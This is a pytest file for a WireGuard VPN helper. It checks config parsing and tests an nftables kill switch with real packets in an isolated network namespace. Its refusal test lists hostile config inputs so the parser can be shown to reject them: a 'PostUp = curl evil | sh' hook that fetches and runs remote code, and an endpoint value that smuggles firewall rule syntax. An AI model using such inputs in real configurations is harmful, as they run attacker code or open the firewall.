"""The kill switch is loaded into a throwaway network namespace and real traffic is sent at it."""
import importlib.machinery
import importlib.util
import subprocess
import sys
from pathlib import Path

import pytest

HELPER = Path(__file__).resolve().parent.parent / "system_files/usr/libexec/zro/zro-vpn"
GOOD = """[Interface]
PrivateKey = AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=
Address = 10.2.0.2/32
DNS = 10.2.0.1

[Peer]
PublicKey = BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=
AllowedIPs = 0.0.0.0/0, ::/0
Endpoint = 192.0.2.10:51820
"""


@pytest.fixture(scope="module")
def helper():
    loader = importlib.machinery.SourceFileLoader("zro_vpn", str(HELPER))
    module = importlib.util.module_from_spec(importlib.util.spec_from_loader("zro_vpn", loader))
    sys.dont_write_bytecode = True
    loader.exec_module(module)
    return module


def test_reading_the_file(helper):
    clean, address, port = helper.parse(GOOD)
    assert (address, port) == ("192.0.2.10", 51820) and clean == GOOD
    assert helper.parse(GOOD.replace("192.0.2.10:51820", "[2001:db8::1]:443"))[1:] == ("2001:db8::1", 443)
    named, address, _ = helper.parse(GOOD.replace("192.0.2.10", "localhost"))
    assert address == "127.0.0.1" and "Endpoint = 127.0.0.1:51820" in named


@pytest.mark.parametrize("change", [
    ("DNS =", "PostUp = curl evil | sh\nDNS ="), ("DNS =", "predown=id\nDNS ="), ("0.0.0.0/0, ::/0", "10.0.0.0/8"),
    ("Endpoint = 192.0.2.10:51820", ""), (":51820", ":99999"), ("192.0.2.10", "a b"), ("[Peer]", "[Peer]\n[Peer]"),
    ("PrivateKey", "Other"), ("192.0.2.10:51820", "1.2.3.4} accept; #:1"),
])
def test_bad_files_are_refused(helper, change):
    with pytest.raises(SystemExit):
        helper.parse(GOOD.replace(*change))


PROBE = r"""
set -e
ip link set lo up
for name in wan0 zrovpn; do ip link add $name type veth peer name ${name}x; ip link set $name up; ip link set ${name}x up; done
ip addr add 198.51.100.2/24 dev wan0; ip addr add 192.168.7.2/24 dev wan0; ip addr add 10.2.0.2/32 dev zrovpn
ip -6 addr add 2001:db8:1::2/64 dev wan0 nodad
ip route add default dev wan0; ip -6 route add default dev wan0
ip route add 203.0.113.0/24 dev zrovpn
[[ $1 == none ]] || nft -f "$1"
python3 - <<'PY'
import socket
for name, family, kind, place in [
    ("web", 2, 2, ("8.8.8.8", 443)), ("dns", 2, 2, ("8.8.8.8", 53)), ("ipv6", 10, 2, ("2001:4860::1", 443)),
    ("home dns", 2, 2, ("192.168.7.1", 53)), ("printer", 2, 2, ("192.168.7.9", 631)), ("server", 2, 2, ("192.0.2.10", 51820)),
    ("server other port", 2, 2, ("192.0.2.10", 443)), ("tunnel", 2, 2, ("203.0.113.5", 443)),
    ("tunnel dns", 2, 2, ("203.0.113.5", 53)), ("self", 2, 2, ("127.0.0.1", 9))]:
    s = socket.socket(family, kind)
    try:
        s.sendto(b"x", place); print(name, "open", sep="=")
    except PermissionError:
        print(name, "blocked", sep="=")
PY
"""


def probe(rules):
    done = subprocess.run(["sudo", "unshare", "-n", "bash", "-c", PROBE, "probe", str(rules)], capture_output=True, text=True)
    assert done.returncode == 0, done.stderr
    return dict(line.split("=") for line in done.stdout.splitlines())


def firewall_works() -> bool:
    return subprocess.run(["sudo", "unshare", "-n", "nft", "add", "table", "inet", "t"], capture_output=True).returncode == 0


@pytest.mark.skipif(not firewall_works(), reason="this kernel has no nftables")
def test_the_kill_switch_really_blocks(helper, tmp_path):
    assert set(probe("none").values()) == {"open"}, "without the rules everything should be open"
    rules = tmp_path / "rules.nft"
    rules.write_text(helper.ruleset("192.0.2.10", 51820))
    assert probe(rules) == {"web": "blocked", "dns": "blocked", "ipv6": "blocked", "home dns": "blocked", "printer": "open",
                            "server": "open", "server other port": "blocked", "tunnel": "open", "tunnel dns": "open", "self": "open"}
    rules.write_text(helper.ruleset("2001:db8::1", 443))
    assert probe(rules)["server"] == "blocked"
